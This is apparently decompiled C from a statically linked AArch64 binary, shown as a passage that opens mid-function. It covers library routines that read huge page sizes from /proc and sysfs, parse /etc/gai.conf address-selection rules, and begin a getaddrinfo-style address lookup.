          iVar3 = 0;
          do {
            iVar3 = uVar5 + iVar3 * 10;
            pbVar7 = pbVar7 + 1;
            uVar5 = *pbVar7 - 0x30;
          } while (uVar5 < 10);
        }
        else {
          iVar3 = 0;
        }
        if (iVar2 == iVar3 || iVar3 < param_1) goto LAB_0044558c;
        FUN_00443e00();
        if (puVar1 == puVar9) break;
        bVar8 = true;
        puVar6 = puVar9;
        while( true ) {
          uVar5 = (uint)(byte)puVar6[0x13];
          puVar9 = puVar6 + *(ushort *)(puVar6 + 0x10);
          if (uVar5 != 0x2e) break;
LAB_0044558c:
          puVar6 = puVar9;
          if (puVar1 == puVar9) {
            if (bVar8) goto LAB_00445598;
            goto LAB_004454e0;
          }
        }
      }
LAB_00445598:
      lVar4 = FUN_00443860(iVar2,0,0);
    } while (-1 < lVar4);
    uVar10 = 0;
LAB_00445628:
    FUN_00443e00(iVar2);
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return uVar10;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00445e00 @ 00445e00 ----

void FUN_00445e00(ulong param_1,ulong *param_2,uint *param_3)

{
  byte bVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  long lVar6;
  byte *pbVar7;
  uint uVar8;
  ulong uVar9;
  undefined1 *puVar10;
  undefined1 auStack_458 [1016];
  undefined8 local_60;
  long local_58;
  
  local_60 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  *param_2 = 0;
  *param_3 = 0;
  if (param_1 == 0) {
    lVar5 = 0;
    iVar3 = FUN_004440e0("/proc/meminfo",0);
    if (iVar3 != -1) {
      lVar6 = FUN_0047b6c0(iVar3,auStack_458,0x1ff,0);
      while (-1 < lVar6) {
        auStack_458[lVar6] = 0;
        lVar6 = FUN_0043cec0(auStack_458,"Hugepagesize:");
        if (lVar6 != 0) {
          bVar1 = *(byte *)(lVar6 + 0xe);
          uVar8 = bVar1 - 0x30;
          pbVar7 = (byte *)(lVar6 + 0xf);
          lVar5 = 0;
          if (bVar1 == 0x20 || (uVar8 & 0xff) < 10) goto LAB_0044604c;
          break;
        }
        lVar6 = FUN_0043c940(auStack_458,10);
        if (lVar6 == 0) break;
        lVar5 = lVar5 + ((lVar6 + 1) - (long)auStack_458);
        lVar6 = FUN_0047b6c0(iVar3,auStack_458,0x1ff,lVar5);
      }
      FUN_00443e00(iVar3);
    }
    *param_2 = 0;
  }
  else {
    iVar3 = FUN_004440e0("/sys/kernel/mm/hugepages",0x4000,0);
    if (iVar3 != -1) {
      while (lVar5 = FUN_0047a720(iVar3,auStack_458,0x400), 1 < lVar5 + 1U) {
        puVar10 = auStack_458;
        do {
          if (((puVar10[0x13] != '.') &&
              (iVar4 = FUN_0043c664(puVar10 + 0x13,"hugepages-",10), iVar4 == 0)) &&
             (uVar8 = (byte)puVar10[0x1d] - 0x30, (uVar8 & 0xff) < 10)) {
            lVar6 = 0;
            pbVar7 = puVar10 + 0x1e;
            do {
              lVar6 = (long)(int)uVar8 + lVar6 * 10;
              uVar8 = *pbVar7 - 0x30;
              pbVar7 = pbVar7 + 1;
            } while ((uVar8 & 0xff) < 10);
            if (param_1 == lVar6 * 0x400) {
              uVar9 = (param_1 & 0xaaaaaaaaaaaaaaaa) >> 1 | (param_1 & 0x5555555555555555) << 1;
              uVar9 = (uVar9 & 0xcccccccccccccccc) >> 2 | (uVar9 & 0x3333333333333333) << 2;
              uVar9 = (uVar9 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar9 & 0xf0f0f0f0f0f0f0f) << 4;
              uVar9 = (uVar9 & 0xff00ff00ff00ff00) >> 8 | (uVar9 & 0xff00ff00ff00ff) << 8;
              uVar9 = (uVar9 & 0xffff0000ffff0000) >> 0x10 | (uVar9 & 0xffff0000ffff) << 0x10;
              *param_2 = param_1;
              *param_3 = (int)LZCOUNT(uVar9 >> 0x20 | uVar9 << 0x20) << 0x1a | 0x40000;
              goto LAB_00445f40;
            }
          }
          puVar10 = puVar10 + *(ushort *)(puVar10 + 0x10);
        } while (puVar10 != auStack_458 + lVar5);
      }
LAB_00445f40:
      FUN_00443e00(iVar3);
    }
  }
LAB_00445f50:
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return;
LAB_0044604c:
  do {
    bVar2 = bVar1 == 0x20;
    bVar1 = *pbVar7;
    lVar6 = (long)(int)uVar8 + lVar5 * 10;
    if (bVar2) {
      lVar6 = lVar5;
    }
    uVar8 = bVar1 - 0x30;
    pbVar7 = pbVar7 + 1;
    lVar5 = lVar6;
  } while (bVar1 == 0x20 || (uVar8 & 0xff) < 10);
  uVar9 = lVar6 << 10;
  FUN_00443e00(iVar3);
  *param_2 = uVar9;
  if (uVar9 != 0) {
    uVar9 = (uVar9 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar9 & 0x5555555555555555) << 1;
    uVar9 = (uVar9 & 0xcccccccccccccccc) >> 2 | (uVar9 & 0x3333333333333333) << 2;
    uVar9 = (uVar9 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar9 & 0xf0f0f0f0f0f0f0f) << 4;
    uVar9 = (uVar9 & 0xff00ff00ff00ff00) >> 8 | (uVar9 & 0xff00ff00ff00ff) << 8;
    uVar9 = (uVar9 & 0xffff0000ffff0000) >> 0x10 | (uVar9 & 0xffff0000ffff) << 0x10;
    *param_3 = (int)LZCOUNT(uVar9 >> 0x20 | uVar9 << 0x20) << 0x1a | 0x40000;
  }
  goto LAB_00445f50;
}

// ---- FUN_00448ecc @ 00448ecc ----

void FUN_00448ecc(void)

{
  undefined8 uVar1;
  undefined8 uVar2;
  uint uVar3;
  ushort uVar4;
  bool bVar5;
  int iVar6;
  uint *puVar7;
  undefined8 uVar8;
  long lVar9;
  undefined1 *puVar10;
  ushort *puVar11;
  undefined *puVar12;
  undefined8 *puVar13;
  undefined *puVar14;
  uint *puVar15;
  undefined *puVar16;
  undefined8 *puVar17;
  long lVar18;
  ulong uVar19;
  byte *pbVar20;
  byte *pbVar21;
  byte *pbVar22;
  byte *pbVar23;
  ulong uVar24;
  undefined8 *puVar25;
  uint *puVar26;
  undefined8 *puVar27;
  ulong uVar28;
  uint uVar29;
  byte local_142;
  byte local_141;
  undefined8 *local_140;
  ulong local_138;
  undefined8 *local_130;
  ulong local_128;
  byte *local_120;
  undefined8 uStack_118;
  byte *local_110;
  byte *local_108;
  int local_100;
  int iStack_fc;
  int local_f8;
  uint local_f4;
  undefined1 auStack_f0 [88];
  undefined8 local_98;
  undefined8 uStack_90;
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  local_142 = 0;
  local_141 = 0;
  local_140 = (undefined8 *)0x0;
  local_138 = 0;
  local_130 = (undefined8 *)0x0;
  local_128 = 0;
  puVar7 = (uint *)FUN_0042a620("/etc/gai.conf",&DAT_004dad78);
  if (puVar7 != (uint *)0x0) {
    uVar8 = FUN_00478580();
    iVar6 = FUN_00443800(uVar8,auStack_f0);
    if (iVar6 == 0) {
      uVar3 = *puVar7;
      local_120 = (byte *)0x0;
      uStack_118 = 0;
      *puVar7 = uVar3 | 0x8000;
      if ((uVar3 >> 4 & 1) == 0) {
        lVar18 = tpidr_el0;
        puVar25 = (undefined8 *)(lVar18 + 0x30);
        uVar28 = 0;
        puVar26 = (uint *)0x0;
        bVar5 = false;
LAB_00448f80:
        do {
          lVar9 = FUN_0046f000(&local_120,&uStack_118,puVar7);
          pbVar21 = local_120;
          if (lVar9 < 1) break;
          puVar10 = (undefined1 *)FUN_0043c200(local_120,0x23);
          if (puVar10 != (undefined1 *)0x0) {
            *puVar10 = 0;
            pbVar21 = local_120;
          }
          uVar24 = (ulong)*pbVar21;
          puVar11 = (ushort *)*puVar25;
          uVar4 = puVar11[uVar24];
          while ((uVar4 >> 0xd & 1) != 0) {
            pbVar21 = pbVar21 + 1;
            uVar24 = (ulong)*pbVar21;
            uVar4 = puVar11[uVar24];
          }
          pbVar20 = pbVar21;
          if ((int)uVar24 == 0) goto LAB_00449140;
          while ((uVar4 & 0x2000) == 0) {
            pbVar23 = pbVar20 + 1;
            uVar24 = (ulong)*pbVar23;
            if (*pbVar23 == 0) {
              uVar4 = *puVar11;
              lVar9 = (long)pbVar23 - (long)pbVar21;
              goto LAB_00449038;
            }
            pbVar20 = pbVar23;
            uVar4 = puVar11[uVar24];
          }
          lVar9 = (long)pbVar20 - (long)pbVar21;
          *pbVar20 = 0;
          uVar24 = (ulong)pbVar20[1];
          puVar11 = (ushort *)*puVar25;
          uVar4 = puVar11[uVar24];
LAB_00449038:
          pbVar20 = pbVar20 + 1;
          uVar4 = uVar4 & 0x2000;
          while (uVar4 != 0) {
            pbVar20 = pbVar20 + 1;
            uVar24 = (ulong)*pbVar20;
            uVar4 = puVar11[uVar24] >> 0xd & 1;
          }
          pbVar23 = pbVar20;
          if ((int)uVar24 != 0) {
            do {
              pbVar22 = pbVar23;
              if ((puVar11[uVar24] >> 0xd & 1) != 0) {
                if (pbVar22 == pbVar21) goto LAB_00449140;
                *pbVar22 = 0;
                puVar11 = (ushort *)*puVar25;
                uVar24 = (ulong)pbVar22[1];
                goto LAB_0044908c;
              }
              pbVar23 = pbVar22 + 1;
              uVar24 = (ulong)*pbVar23;
            } while (*pbVar23 != 0);
            uVar24 = 0;
            if (pbVar23 != pbVar21) {
LAB_0044908c:
              pbVar22 = pbVar22 + 1;
              uVar4 = puVar11[uVar24];
              goto joined_r0x00449098;
            }
            uVar3 = *puVar7;
joined_r0x004492e8:
            if ((uVar3 >> 4 & 1) != 0) break;
            goto LAB_00448f80;
          }
          if (pbVar20 == pbVar21) {
LAB_00449140:
            uVar3 = *puVar7;
            goto joined_r0x004492e8;
          }
          pbVar22 = pbVar20;
          if ((*puVar11 >> 0xd & 1) != 0) {
            do {
              pbVar22 = pbVar22 + 1;
              uVar24 = (ulong)*pbVar22;
              uVar4 = puVar11[uVar24];
joined_r0x00449098:
            } while ((uVar4 >> 0xd & 1) != 0);
            pbVar23 = pbVar22;
            if ((int)uVar24 != 0) {
              while ((puVar11[uVar24] >> 0xd & 1) == 0) {
                pbVar23 = pbVar23 + 1;
                if (*pbVar23 == 0) break;
                uVar24 = (ulong)(uint)*pbVar23;
              }
            }
          }
          *pbVar23 = 0;
          if (lVar9 == 7) {
            iVar6 = FUN_0043c380(pbVar21,"scopev4");
            if (iVar6 == 0) {
              *(undefined4 *)(lVar18 + 0x50) = 0;
              puVar10 = (undefined1 *)FUN_0043c200(pbVar20,0x2f);
              if (puVar10 == (undefined1 *)0x0) {
                local_110 = (byte *)0x0;
              }
              else {
                local_110 = puVar10 + 1;
                *puVar10 = 0;
              }
              iVar6 = FUN_0047dd40(10,pbVar20,&local_100);
              pbVar21 = local_110;
              if (iVar6 == 0) {
                iVar6 = FUN_0047dd40(2,pbVar20,&local_f4);
                pbVar21 = local_110;
                if (iVar6 != 0) {
                  if (local_110 == (byte *)0x0) {
                    uVar24 = 0x20;
                  }
                  else {
                    uVar24 = FUN_0046d5c0(local_110,&local_108,10);
                    if ((((pbVar21 == local_108) || (*local_108 != 0)) ||
                        (uVar24 == 0xffffffffffffffff)) || (0x20 < uVar24)) goto LAB_00449140;
                  }
                  uVar19 = FUN_0046d5c0(pbVar22,&local_108,10);
                  uVar3 = local_f4;
                  if (((pbVar22 != local_108) && (*local_108 == 0)) &&
                     ((uVar19 != 0xffffffffffffffff && (uVar19 < 0x80000000)))) {
                    puVar15 = (uint *)FUN_00439ba0(0x18);
                    if (puVar15 == (uint *)0x0) goto LAB_00449340;
                    uVar8 = 0;
                    if (uVar24 != 0) {
                      uVar29 = -1 << (ulong)(0x80U - (int)(uVar24 + 0x60) & 0x1f);
                      uVar29 = (uVar29 & 0xff00ff00) >> 8 | (uVar29 & 0xff00ff) << 8;
                      uVar29 = uVar29 >> 0x10 | uVar29 << 0x10;
                      uVar8 = CONCAT44(uVar29,uVar3 & uVar29);
                    }
                    uVar28 = uVar28 + 1;
                    *(undefined8 *)puVar15 = uVar8;
                    puVar15[2] = (uint)uVar19;
                    bVar5 = uVar24 + 0x60 == 0x60 || bVar5;
                    *(uint **)(puVar15 + 4) = puVar26;
                    puVar26 = puVar15;
                  }
                }
              }
              else if ((local_100 == 0 && iStack_fc == 0) && (local_f8 == -0x10000)) {
                if (local_110 == (byte *)0x0) {
                  lVar9 = 0x80;
                }
                else {
                  lVar9 = FUN_0046d5c0(local_110,&local_108,10);
                  if ((((pbVar21 == local_108) || (*local_108 != 0)) || (lVar9 == -1)) ||
                     (0x20 < lVar9 - 0x60U)) goto LAB_00449140;
                }
                uVar24 = FUN_0046d5c0(pbVar22,&local_108,10);
                uVar3 = local_f4;
                if (((pbVar22 != local_108) && (*local_108 == 0)) &&
                   ((uVar24 != 0xffffffffffffffff && (uVar24 < 0x80000000)))) {
                  puVar15 = (uint *)FUN_00439ba0(0x18);
                  if (puVar15 == (uint *)0x0) goto LAB_00449340;
                  uVar29 = 0;
                  if (lVar9 != 0x60) {
                    uVar29 = -1 << (ulong)(0x80U - (int)lVar9 & 0x1f);
                  }
                  uVar29 = (uVar29 & 0xff00ff00) >> 8 | (uVar29 & 0xff00ff) << 8;
                  uVar29 = uVar29 >> 0x10 | uVar29 << 0x10;
                  *puVar15 = uVar3 & uVar29;
                  puVar15[1] = uVar29;
                  uVar28 = uVar28 + 1;
                  puVar15[2] = (uint)uVar24;
                  *(uint **)(puVar15 + 4) = puVar26;
                  bVar5 = lVar9 == 0x60 || bVar5;
                  puVar26 = puVar15;
                }
              }
            }
            goto LAB_00449140;
          }
          if (7 < lVar9) {
            if (((lVar9 != 10) || (iVar6 = FUN_0043c380(pbVar21,"precedence"), iVar6 != 0)) ||
               (uVar24 = FUN_00448c88(&local_130,&local_128,&local_141,pbVar20,pbVar22,&local_110),
               (uVar24 & 1) != 0)) goto LAB_00449140;
LAB_00449340:
            FUN_0043a32c(local_120);
            FUN_00429f80(puVar7);
            puVar25 = local_140;
            goto joined_r0x00449354;
          }
          if (lVar9 != 5) {
            if ((lVar9 == 6) && (iVar6 = FUN_0043c380(pbVar21,"reload"), iVar6 == 0)) {
              iVar6 = FUN_0043c380(pbVar20,&DAT_004dada0);
              DAT_00534528 = (uint)(iVar6 == 0);
              if (iVar6 == 0) {
                DAT_0053452c = 1;
              }
            }
            goto LAB_00449140;
          }
          iVar6 = FUN_0043c380(pbVar21,"label");
          if (iVar6 != 0) goto LAB_00449140;
          uVar24 = FUN_00448c88(&local_140,&local_138,&local_142,pbVar20,pbVar22,&local_110);
          if ((uVar24 & 1) == 0) goto LAB_00449340;
        } while ((*puVar7 >> 4 & 1) == 0);
        uVar24 = local_138;
        FUN_0043a32c(local_120);
        FUN_00429f80(puVar7);
        if (uVar24 != 0) {
          if ((local_142 & 1) == 0) {
            uVar24 = uVar24 + 1;
            puVar12 = (undefined *)FUN_00439ba0(uVar24 * 0x18);
            puVar25 = local_140;
            if (puVar12 != (undefined *)0x0) {
              uVar3 = (int)uVar24 - 1;
              uVar19 = (ulong)uVar3;
              puVar25 = (undefined8 *)(puVar12 + (long)(int)uVar3 * 0x18);
              *puVar25 = 0;
              puVar25[1] = 0;
              puVar25[2] = 0x100000000;
              goto LAB_00449184;
            }
          }
          else {
            puVar12 = (undefined *)FUN_00439ba0(uVar24 * 0x18);
            puVar25 = local_140;
            if (puVar12 != (undefined *)0x0) {
              uVar19 = uVar24 & 0xffffffff;
LAB_00449184:
              puVar25 = local_140;
              if (0 < (int)uVar19) {
                puVar17 = (undefined8 *)(puVar12 + uVar19 * 0x18 + -0x18);
                puVar27 = local_140;
                do {
                  uVar8 = *puVar27;
                  uVar2 = puVar27[1];
                  puVar13 = puVar17 + -3;
                  uVar1 = puVar27[2];
                  puVar27 = (undefined8 *)puVar27[3];
                  *puVar17 = uVar8;
                  puVar17[1] = uVar2;
                  puVar17[2] = uVar1;
                  puVar17 = puVar13;
                } while ((undefined8 *)
                         (puVar12 + uVar19 * 0x18 + (ulong)((int)uVar19 - 1) * -0x18 + -0x30) !=
                         puVar13);
              }
              while (puVar25 != (undefined8 *)0x0) {
                puVar27 = (undefined8 *)puVar25[3];
                FUN_0043a32c(puVar25);
                puVar25 = puVar27;
              }
              local_140 = (undefined8 *)0x0;
              FUN_004653ec(puVar12,uVar24,0x18,FUN_00447e20);
              if (local_128 != 0) goto LAB_004495b4;
              goto LAB_00449218;
            }
          }
joined_r0x00449354:
          while (puVar27 = local_130, puVar25 != (undefined8 *)0x0) {
            puVar27 = (undefined8 *)puVar25[3];
            FUN_0043a32c(puVar25);
            puVar25 = puVar27;
          }
          while (puVar27 != (undefined8 *)0x0) {
            puVar25 = (undefined8 *)puVar27[3];
            FUN_0043a32c(puVar27);
            puVar27 = puVar25;
          }
          while (puVar26 != (uint *)0x0) {
            puVar7 = *(uint **)(puVar26 + 4);
            FUN_0043a32c(puVar26);
            puVar26 = puVar7;
          }
          goto LAB_004493c4;
        }
        puVar12 = &DAT_004e1c58;
        if (local_128 == 0) {
LAB_00449218:
          puVar16 = &DAT_004e1d18;
        }
        else {
LAB_004495b4:
          uVar24 = local_128;
          if ((local_141 & 1) == 0) {
            uVar24 = local_128 + 1;
            puVar16 = (undefined *)FUN_00439ba0(uVar24 * 0x18);
            if (puVar16 == (undefined *)0x0) goto LAB_004498e8;
            uVar3 = (int)uVar24 - 1;
            uVar19 = (ulong)uVar3;
            puVar25 = (undefined8 *)(puVar16 + (long)(int)uVar3 * 0x18);
            *puVar25 = 0;
            puVar25[1] = 0;
            puVar25[2] = 0x2800000000;
          }
          else {
            puVar16 = (undefined *)FUN_00439ba0(local_128 * 0x18);
            if (puVar16 == (undefined *)0x0) {
LAB_004498e8:
              puVar25 = local_140;
              if (puVar12 != &DAT_004e1c58) {
                FUN_0043a32c(puVar12);
                puVar25 = local_140;
              }
              goto joined_r0x00449354;
            }
            uVar19 = uVar24 & 0xffffffff;
          }
          puVar25 = local_130;
          if (0 < (int)uVar19) {
            puVar17 = (undefined8 *)(puVar16 + uVar19 * 0x18 + -0x18);
            puVar27 = local_130;
            do {
              uVar8 = *puVar27;
              uVar2 = puVar27[1];
              puVar13 = puVar17 + -3;
              uVar1 = puVar27[2];
              puVar27 = (undefined8 *)puVar27[3];
              *puVar17 = uVar8;
              puVar17[1] = uVar2;
              puVar17[2] = uVar1;
              puVar17 = puVar13;
            } while (puVar13 !=
                     (undefined8 *)
                     (puVar16 + uVar19 * 0x18 + (ulong)((int)uVar19 - 1) * -0x18 + -0x30));
          }
          while (puVar25 != (undefined8 *)0x0) {
            puVar27 = (undefined8 *)puVar25[3];
            FUN_0043a32c(puVar25);
            puVar25 = puVar27;
          }
          local_130 = (undefined8 *)0x0;
          FUN_004653ec(puVar16,uVar24,0x18,FUN_00447e20);
        }
        if (uVar28 == 0) {
          puVar14 = &DAT_004e1d90;
        }
        else {
          if (bVar5) {
            puVar14 = (undefined *)FUN_00439ba0(uVar28 * 0xc);
            if (puVar14 == (undefined *)0x0) {
LAB_00449900:
              if (puVar12 != &DAT_004e1c58) {
                FUN_0043a32c(puVar12);
              }
              puVar25 = local_140;
              if (puVar16 != &DAT_004e1d18) {
                FUN_0043a32c(puVar16);
                puVar25 = local_140;
              }
              goto joined_r0x00449354;
            }
            uVar24 = uVar28 & 0xffffffff;
          }
          else {
            uVar28 = uVar28 + 1;
            puVar14 = (undefined *)FUN_00439ba0(uVar28 * 0xc);
            if (puVar14 == (undefined *)0x0) goto LAB_00449900;
            uVar3 = (int)uVar28 - 1;
            uVar24 = (ulong)uVar3;
            lVar18 = (long)(int)uVar3 * 0xc;
            *(undefined8 *)(puVar14 + lVar18) = 0;
            *(undefined4 *)(puVar14 + lVar18 + 8) = 0xe;
          }
          if (0 < (int)uVar24) {
            puVar25 = (undefined8 *)(puVar14 + uVar24 * 0xc + -0xc);
            puVar7 = puVar26;
            do {
              puVar27 = (undefined8 *)((long)puVar25 + -0xc);
              uVar3 = puVar7[2];
              *puVar25 = *(undefined8 *)puVar7;
              *(uint *)(puVar25 + 1) = uVar3;
              puVar7 = *(uint **)(puVar7 + 4);
              puVar25 = puVar27;
            } while (puVar27 !=
                     (undefined8 *)
                     (puVar14 + uVar24 * 0xc + (ulong)((int)uVar24 - 1) * -0xc + -0x18));
          }
          while (puVar26 != (uint *)0x0) {
            puVar7 = *(uint **)(puVar26 + 4);
            FUN_0043a32c(puVar26);
            puVar26 = puVar7;
          }
          FUN_004653ec(puVar14,uVar28,0xc,FUN_00447e4c);
        }
      }
      else {
        puVar12 = &DAT_004e1c58;
        FUN_00429f80(puVar7);
        puVar16 = &DAT_004e1d18;
        puVar14 = &DAT_004e1d90;
      }
      bVar5 = DAT_00534518 != &DAT_004e1c58;
      DAT_00534518 = puVar12;
      if (bVar5) {
        FUN_0043a32c();
      }
      bVar5 = DAT_00534520 != &DAT_004e1d18;
      DAT_00534520 = puVar16;
      if (bVar5) {
        FUN_0043a32c();
      }
      bVar5 = DAT_00534510 != &DAT_004e1d90;
      DAT_00534510 = puVar14;
      if (bVar5) {
        FUN_0043a32c();
      }
      DAT_00534530 = local_98;
      DAT_00534538 = uStack_90;
      goto LAB_004493c8;
    }
    FUN_00429f80(puVar7);
  }
LAB_004493c4:
  FUN_00448e40();
LAB_004493c8:
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00449930 @ 00449930 ----
int FUN_00449930(long *param_1,char *param_2,uint *param_3,long *param_4)

{
  char *pcVar1;
  undefined2 *puVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  char cVar6;
  undefined1 uVar7;
  long lVar8;
  uint *puVar9;
  uint *puVar10;
  int iVar11;
  uint uVar12;
  undefined4 uVar13;
  long lVar14;
  bool bVar15;
  bool bVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  long *plVar24;
  uint *puVar25;
  long lVar26;
  ulong uVar27;
  uint *puVar28;
  ulong uVar29;
  code *pcVar30;
  long *plVar31;
  ulong *******pppppppuVar32;
  uint *puVar33;
  long *plVar34;
  ulong *******pppppppuVar35;
  ulong *******pppppppuVar36;
  long lVar37;
  ulong uVar38;
  byte bVar39;
  ulong *******pppppppuVar40;
  undefined2 *puVar41;
  long lVar42;
  long lVar43;
  char **ppcVar44;
  undefined8 uVar45;
  uint uVar46;
  long lVar47;
  undefined4 *puVar48;
  undefined8 uVar49;
  long *local_b18;
  byte local_aba;
  byte local_ab9;
  uint local_ab8;
  uint local_ab4;
  long local_ab0;
  undefined2 *local_aa8;
  ulong local_aa0;
  long local_a98;
  char *local_a90;
  uint local_a88;
  ulong *******local_a80;
  long *local_a78;
  long *local_a70;
  undefined8 local_a68;
  long *local_a60;
  uint local_a58;
  undefined4 uStack_a54;
  undefined8 local_a40;
  undefined8 uStack_a38;
  undefined8 uStack_a30;
  undefined8 uStack_a28;
  undefined8 local_a20;
  undefined8 uStack_a18;
  undefined1 local_a10 [16];
  uint local_a00;
  uint uStack_9fc;
  undefined4 uStack_9f8;
  undefined4 uStack_9f4;
  uint local_9f0;
  undefined1 local_9ec [12];
  undefined1 local_9e0 [16];
  undefined1 auStack_9d0 [16];
  long local_9b8;
  long local_9b0;
  undefined1 *local_990;
  undefined8 uStack_988;
  undefined1 auStack_980 [592];
  undefined8 local_730;
  undefined1 local_580 [16];
  undefined1 local_570 [16];
  undefined1 auStack_560 [16];
  undefined1 local_550 [16];
  undefined1 local_540 [16];
  undefined1 local_530 [16];
  undefined1 auStack_520 [16];
  undefined1 local_510 [16];
  undefined1 local_500 [16];
  undefined1 local_4f0 [16];
  undefined1 auStack_168 [256];
  long local_68;
  
  local_730 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  local_ab0 = 0;
  if (param_1 == (long *)0x0) {
    if (param_2 != (char *)0x0) {
      cVar6 = *param_2;
joined_r0x0044a168:
      if ((cVar6 != '*') || (param_1 = (long *)0x0, param_2[1] != '\0')) goto LAB_00449998;
    }
LAB_00449b24:
    iVar17 = -2;
  }
  else {
    if (((char)*param_1 == '*') && (*(char *)((long)param_1 + 1) == '\0')) {
      if (param_2 != (char *)0x0) {
        cVar6 = *param_2;
        param_1 = (long *)0x0;
        goto joined_r0x0044a168;
      }
      goto LAB_00449b24;
    }
    if ((param_2 != (char *)0x0) && ((*param_2 == '*' && (param_2[1] == '\0')))) {
      param_2 = (char *)0x0;
    }
LAB_00449998:
    if (param_3 == (uint *)0x0) {
      param_3 = (uint *)&UNK_004e1db8;
LAB_0044a11c:
      local_aa0 = 0;
      local_aa8 = (undefined2 *)0x0;
      local_ab9 = 0;
      local_aba = 0;
      FUN_0047cf80(&local_aba,&local_ab9,&local_aa8,&local_aa0);
      uVar46 = param_3[1];
      if (uVar46 == 0) {
        if ((local_aba & 1) == 0) {
          bVar39 = 1;
          if ((local_ab9 & 1) != 0) {
            uVar20 = 10;
LAB_0044a238:
            puVar25 = param_3 + 2;
            uVar49 = *(undefined8 *)param_3;
            puVar33 = param_3 + 4;
            puVar9 = param_3 + 6;
            puVar28 = param_3 + 8;
            puVar10 = param_3 + 10;
            param_3 = (uint *)&local_a40;
            uStack_a38 = *(undefined8 *)puVar25;
            uStack_a28 = *(undefined8 *)puVar9;
            uStack_a30 = *(undefined8 *)puVar33;
            local_a40 = CONCAT44(uVar20,(uint)uVar49);
            local_a20 = *(undefined8 *)puVar28;
            uStack_a18 = *(undefined8 *)puVar10;
            bVar39 = 1;
          }
        }
        else {
          uVar20 = 2;
          bVar39 = local_ab9;
          if ((local_ab9 & 1) == 0) goto LAB_0044a238;
        }
      }
      else {
        bVar39 = local_aba;
        if ((uVar46 == 2) || (bVar39 = local_ab9, uVar46 == 10)) {
          if ((bVar39 & 1) == 0) {
            FUN_0047d700(local_aa8);
            goto LAB_00449b24;
          }
        }
        else {
          bVar39 = 1;
        }
      }
LAB_004499e0:
      if ((param_2 == (char *)0x0) || (*param_2 == '\0')) {
        local_580 = ZEXT816(0);
        local_990 = auStack_980;
        uStack_988 = 0x400;
        ppcVar44 = (char **)0x0;
        local_570 = local_580;
        auStack_560 = local_580;
        local_550 = local_580;
        local_540 = local_580;
        local_530 = local_580;
        auStack_520 = local_580;
        local_510 = local_580;
        local_500 = local_580;
        local_4f0 = local_580;
        uVar46 = param_3[2];
        uVar23 = param_3[3];
        if (uVar46 != 0 || uVar23 != 0) goto joined_r0x00449a34;
        puVar28 = &DAT_004e1dfc;
        uVar46 = 0;
LAB_0044a288:
        uStack_988 = 0x400;
        uVar29 = 0;
        local_580 = local_4f0;
        local_570 = local_4f0;
        auStack_560 = local_4f0;
        local_550 = local_4f0;
        local_540 = local_4f0;
        local_530 = local_4f0;
        auStack_520 = local_4f0;
        local_510 = local_4f0;
        local_500 = local_4f0;
        do {
          if ((*(byte *)((long)puVar28 + 9) & 1) != 0) {
            lVar47 = uVar29 * 0x10;
            uVar29 = (ulong)((int)uVar29 + 1);
            *(undefined8 *)(local_580 + lVar47) = *(undefined8 *)puVar28;
            *(uint *)(local_580 + lVar47 + 8) = uVar46;
            local_570[lVar47 + -4] = 1;
          }
          pcVar1 = (char *)((long)puVar28 + 0x1e);
          puVar28 = puVar28 + 5;
        } while (*pcVar1 != '\0');
LAB_00449b98:
        local_a10._0_12_ = ZEXT812(0);
        local_a10._12_4_ = 0;
        local_a80 = (ulong *******)local_a10;
        local_a78 = (long *)0x0;
        local_a70 = (long *)0x0;
        local_a68 = 0;
        local_a00 = local_a10._0_4_;
        uVar23 = 0;
        uStack_9fc = local_a10._4_4_;
        uVar21 = 0;
        uStack_9f8 = 0;
        uVar20 = uStack_9f8;
        uStack_9f4 = 0;
        uVar13 = uStack_9f4;
        local_9ec._8_4_ = 0;
        local_9ec._0_8_ = local_a10._4_8_;
        local_9e0 = local_a10;
        auStack_9d0 = local_a10;
        uVar46 = *param_3;
        local_a00 = uVar23;
        if (param_1 == (long *)0x0) {
          uVar22 = param_3[1];
          uStack_9fc = (uint)DAT_004e6db8;
          uStack_9f8 = (undefined4)((ulong)DAT_004e6db8 >> 0x20);
          uStack_9f4 = (undefined4)DAT_004e6dc0;
          local_9f0 = (uint)((ulong)DAT_004e6dc0 >> 0x20);
          if (uVar22 == 0) {
            pppppppuVar40 = (ulong *******)(local_9ec + 4);
            local_a10._8_8_ = 0;
            local_a10._0_8_ = pppppppuVar40;
            local_a00 = 10;
            if ((uVar46 & 1) == 0) {
              local_9e0._0_12_ = ZEXT412(2) << 0x40;
              local_9e0._12_4_ = 0;
LAB_0044aa14:
              *(undefined4 *)((long)pppppppuVar40 + 0x14) = 0x100007f;
LAB_0044aa20:
              uVar46 = *param_3;
              uVar21 = uStack_9fc;
              uVar20 = uStack_9f8;
              uVar13 = uStack_9f4;
              uVar23 = local_9f0;
            }
            else {
              local_9e0._0_12_ = ZEXT412(2) << 0x40;
              local_9e0._12_4_ = 0;
              uVar46 = *param_3;
            }
          }
          else if (uVar22 == 10) {
            local_a00 = uVar22;
            if ((uVar46 & 1) == 0) {
              uVar21 = uStack_9fc;
              uVar20 = uStack_9f8;
              uVar13 = uStack_9f4;
              uVar23 = local_9f0;
            }
          }
          else if (uVar22 == 2) {
            local_a00 = uVar22;
            pppppppuVar40 = (ulong *******)local_a10;
            uStack_9fc = uVar21;
            uStack_9f8 = uVar20;
            uStack_9f4 = uVar13;
            local_9f0 = uVar23;
            if ((uVar46 & 1) == 0) goto LAB_0044aa14;
